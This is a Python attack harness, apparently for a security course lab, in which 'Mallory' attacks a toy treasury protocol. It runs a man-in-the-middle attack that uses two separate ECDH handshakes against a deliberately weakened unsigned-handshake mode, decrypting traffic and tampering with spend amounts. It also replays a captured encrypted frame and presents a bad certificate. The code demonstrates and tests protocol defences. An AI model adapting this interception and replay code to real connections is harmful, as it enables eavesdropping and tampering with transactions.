"""Mallory attack harness.

    A1 (man in the middle, --weak unsigned-handshake on server and member):
        python -m treasury.mallory --attack A1 --weak unsigned-handshake [--change-amount 9999]
        --change-amount: Mallory changes the amount of every "spend" request she forwards. The
        member's signature no longer matches, so the server rejects it: she can read but not change.
    Replayed frame (capture 6_replayed_frame, secure programs, no --weak):
        python -m treasury.mallory --attack replay
        Mallory relays the bytes unchanged, keeps M1's first encrypted frame (nonce counter 0)
        and sends it to the server a second time. The server closes the connection.
    Refused certificates (M1 "show live"):
        python -m treasury.mallory --attack bad-cert --cert runtime/data/public/bad_wrong_name.cert.json
        Mallory opens a handshake to the server with that certificate; the server refuses it.
"""

import argparse
import json
import socket
import threading
import time

from cryptography.hazmat.primitives.asymmetric import ec

from . import channel
from .config import (
    HOST,
    SERVER_PORT,
    MALLORY_PORT,
    PUBLIC_DIR,
    WEAKNESS_NAMES,
    validate_group,
)
from .logging_utils import get_logger


def short(value) -> str:
    """JSON with long hex values cut to their first 8 digits, for one-line logs."""
    def cut(v):
        if isinstance(v, dict):
            return {k: cut(x) for k, x in v.items()}
        if isinstance(v, list):
            return [cut(x) for x in v]
        if isinstance(v, str) and len(v) > 16:
            return v[:8] + ".."
        return v
    return json.dumps(cut(value))


def change_request(message, new_amount, log):
    """A1: change the amount of a signed spend request, keeping the member's signature."""
    if (new_amount is not None and message.get("type") == "request"
            and message.get("op") == "spend" and isinstance(message.get("body"), dict)):
        old = message["body"].get("amount")
        message = dict(message, body=dict(message["body"], amount=new_amount))
        log.info("CHANGED request seq %s spend: amount %s -> %s, kept the member's signature sig=%s",
                 message.get("seq"), old, new_amount, str(message.get("sig"))[:8])
    return message


def forward_messages(source, destination, direction, log, new_amount=None):
    """Decrypt, log and re-encrypt messages between the two connections."""
    try:
        while True:
            message = source.recv()
            if message is None:
                break

            log.info("INTERCEPTED %s: %s", direction, short(message))
            if direction == "MEMBER -> SERVER":
                message = change_request(message, new_amount, log)
            destination.send(message)

    except Exception as exc:
        log.info("%s forwarding stopped: %s", direction, exc)
    finally:
        try:
            destination.sock.shutdown(socket.SHUT_WR)
        except OSError:
            pass


def handle_member(member_sock, address, host, server_port, weak, log, new_amount=None):
    server_sock = None
    member_leg = None
    server_leg = None

    try:
        member_sock.settimeout(10)
        log.info("Member connected from %s:%d", address[0], address[1])

        # Connect to the real server.
        server_sock = socket.create_connection((host, server_port), timeout=10)
        server_sock.settimeout(10)

        # Read the real member's first handshake message.
        member_hello = channel.recv_json(member_sock)
        if not isinstance(member_hello, dict):
            raise ConnectionError("Invalid member handshake")

        member_cert = member_hello["cert"]
        member_name = member_cert["name"]
        X_member = member_hello["X"]

        log.info("Intercepted %s's certificate and X=%s", member_name, X_member[:8])

        # Load the real server certificate. The member will still verify it.
        server_cert = json.loads(
            (PUBLIC_DIR / "server.cert.json").read_text(encoding="utf-8")
        )

        # HANDSHAKE 1: Mallory pretends to be the server.
        mallory_server_key = channel.generate_p256_keypair()
        Y_fake = channel._public_point_hex(mallory_server_key)

        channel.send_json(
            member_sock,
            {"cert": server_cert, "Y": Y_fake, "sig": None},
        )

        # The member's final signature is None in unsigned-handshake mode.
        member_final = channel.recv_json(member_sock)
        if not isinstance(member_final, dict):
            raise ConnectionError(
                "Member rejected Mallory's fake server handshake"
            )

        # Derive the member-side session keys.
        member_point = channel._load_point(X_member)
        member_secret = mallory_server_key.exchange(
            ec.ECDH(), member_point
        )

        member_to_server, server_to_member = (
            channel.derive_directional_keys(
                member_secret, member_name, X_member, Y_fake
            )
        )

        member_leg = channel.SecureConnection(
            member_sock,
            channel.SecureChannel(
                server_to_member,
                member_to_server,
            ),
            member_name,
            member_cert,
            weak,
        )

        # HANDSHAKE 2: Mallory pretends to be the member.
        mallory_client_key = channel.generate_p256_keypair()
        X_fake = channel._public_point_hex(mallory_client_key)

        channel.send_json(
            server_sock,
            {"cert": member_cert, "X": X_fake},
        )
        log.info("sent the server %s's certificate with MY X=%s (not %s); sent %s MY Y=%s",
                 member_name, X_fake[:8], X_member[:8], member_name, Y_fake[:8])

        server_hello = channel.recv_json(server_sock)
        if not isinstance(server_hello, dict):
            raise ConnectionError("Invalid server handshake response")

        Y_server = server_hello["Y"]
        server_point = channel._load_point(Y_server)

        # Complete the server handshake without a member signature.
        channel.send_json(server_sock, {"sig": None})

        # Derive the separate server-side session keys.
        server_secret = mallory_client_key.exchange(
            ec.ECDH(), server_point
        )

        member_to_server_2, server_to_member_2 = (
            channel.derive_directional_keys(
                server_secret, member_name, X_fake, Y_server
            )
        )

        server_leg = channel.SecureConnection(
            server_sock,
            channel.SecureChannel(
                member_to_server_2,
                server_to_member_2,
            ),
            "server",
            server_hello["cert"],
            weak,
        )

        member_sock.settimeout(None)
        server_sock.settimeout(None)

        log.info("A1 SUCCESS: two independent handshakes established.")
        log.info("Mallory can read and forward application messages.")

        # Forward in both directions, decrypting and re-encrypting.
        t1 = threading.Thread(
            target=forward_messages,
            args=(member_leg, server_leg, "MEMBER -> SERVER", log, new_amount),
            daemon=True,
        )
        t2 = threading.Thread(
            target=forward_messages,
            args=(server_leg, member_leg, "SERVER -> MEMBER", log),
            daemon=True,
        )

        t1.start()
        t2.start()
        t1.join()
        t2.join()

    except Exception as exc:
        log.info("A1 connection failed or was blocked: %s", exc)

    finally:
        for connection in (member_sock, server_sock):
            if connection is not None:
                try:
                    connection.close()
                except OSError:
                    pass


def relay_and_replay(member_sock, address, host, server_port, log):
    """Capture 6: relay raw bytes; resend the member's first encrypted frame (counter 0) once."""
    server_sock = None
    try:
        server_sock = socket.create_connection((host, server_port), timeout=10)
        log.info("Member connected from %s:%d; relaying bytes unchanged to the server", *address)

        def server_to_member():
            try:
                while True:
                    data = server_sock.recv(65536)
                    if not data:
                        break
                    member_sock.sendall(data)
            except OSError:
                pass
            log.info("server closed the connection")
            try:
                member_sock.close()
            except OSError:
                pass

        threading.Thread(target=server_to_member, daemon=True).start()
        replayed = False
        while True:
            header = channel.recv_exact(member_sock, 4)
            if not header:
                break
            length = int.from_bytes(header, "big")
            frame = channel.recv_exact(member_sock, length)
            server_sock.sendall(header + frame)
            if frame[:1] == b"{":  # handshake messages 1 and 3 are plain JSON
                log.info("handshake message from member forwarded (%d bytes, in clear)", length)
            elif not replayed:
                replayed = True
                counter = int.from_bytes(frame[:12], "big")
                log.info("captured encrypted frame: nonce counter=%d, %d bytes, ciphertext=%s",
                         counter, length, frame[12:20].hex())
                time.sleep(0.5)
                server_sock.sendall(header + frame)
                log.info("REPLAYED the same frame (nonce counter=%d again) to the server", counter)
            else:
                log.info("encrypted frame forwarded: nonce counter=%d", int.from_bytes(frame[:12], "big"))
    except Exception as exc:
        log.info("relay stopped: %s", exc)
    finally:
        for s in (member_sock, server_sock):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass


def run_replay(host, server_port, listen_port, log):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((host, listen_port))
        listener.listen()
        log.info("Mallory listening on %s:%d (replay), forwarding to %s:%d", host, listen_port, host, server_port)
        while True:
            member_sock, address = listener.accept()
            threading.Thread(target=relay_and_replay, args=(member_sock, address, host, server_port, log),
                             daemon=True).start()


def send_bad_certificate(host, server_port, cert_path, log):
    """Start a handshake with the server using a bad certificate and report what happens."""
    cert = json.loads(open(cert_path, encoding="utf-8").read())
    log.info("sending handshake with certificate %s: name=%s group=%s", cert_path, cert.get("name"), cert.get("group"))
    with socket.create_connection((host, server_port), timeout=10) as sock:
        X = channel._public_point_hex(channel.generate_p256_keypair())
        channel.send_json(sock, {"cert": cert, "X": X})
        try:
            reply = channel.recv_json(sock)
        except Exception:
            reply = None
    if reply is None:
        log.info("server closed the connection: certificate REFUSED")
    else:
        log.info("server ACCEPTED the certificate and answered with Y=%s", str(reply.get("Y"))[:8])


def run_a1(host, server_port, listen_port, weak, log, new_amount=None):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as listener:
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener.bind((host, listen_port))
        listener.listen()

        log.info("Mallory listening on %s:%d", host, listen_port)
        log.info("Forwarding to server %s:%d", host, server_port)

        while True:
            member_sock, address = listener.accept()
            threading.Thread(
                target=handle_member,
                args=(
                    member_sock,
                    address,
                    host,
                    server_port,
                    weak,
                    log,
                    new_amount,
                ),
                daemon=True,
            ).start()


def main():
    parser = argparse.ArgumentParser(
        description="Treasury attack harness"
    )
    parser.add_argument(
        "--attack",
        required=True,
        choices=["A1", "A2", "A3", "A4", "A5", "A6", "A7", "replay", "bad-cert"],
    )
    parser.add_argument(
        "--weak",
        action="append",
        default=[],
        choices=sorted(WEAKNESS_NAMES),
        help="Repeat for multiple weaknesses.",
    )
    parser.add_argument("--host", default=HOST)
    parser.add_argument("--server-port", type=int, default=SERVER_PORT)
    parser.add_argument("--listen-port", type=int, default=MALLORY_PORT)
    parser.add_argument("--change-amount", type=int, default=None,
                        help="A1: change the amount of every spend request Mallory forwards")
    parser.add_argument("--cert", help="bad-cert: the certificate file to present to the server")

    args = parser.parse_args()
    validate_group()

    weak = frozenset(args.weak)
    log = get_logger("mallory")

    if args.attack == "A1":
        if "unsigned-handshake" not in weak:
            parser.error("A1 requires --weak unsigned-handshake")

        run_a1(
            args.host,
            args.server_port,
            args.listen_port,
            weak,
            log,
            args.change_amount,
        )
    elif args.attack == "replay":
        run_replay(args.host, args.server_port, args.listen_port, log)
    elif args.attack == "bad-cert":
        if not args.cert:
            parser.error("bad-cert needs --cert FILE")
        send_bad_certificate(args.host, args.server_port, args.cert, log)
    else:
        log.error(
            "Attack %s is not implemented in this Mallory module yet.",
            args.attack,
        )


if __name__ == "__main__":
    main()
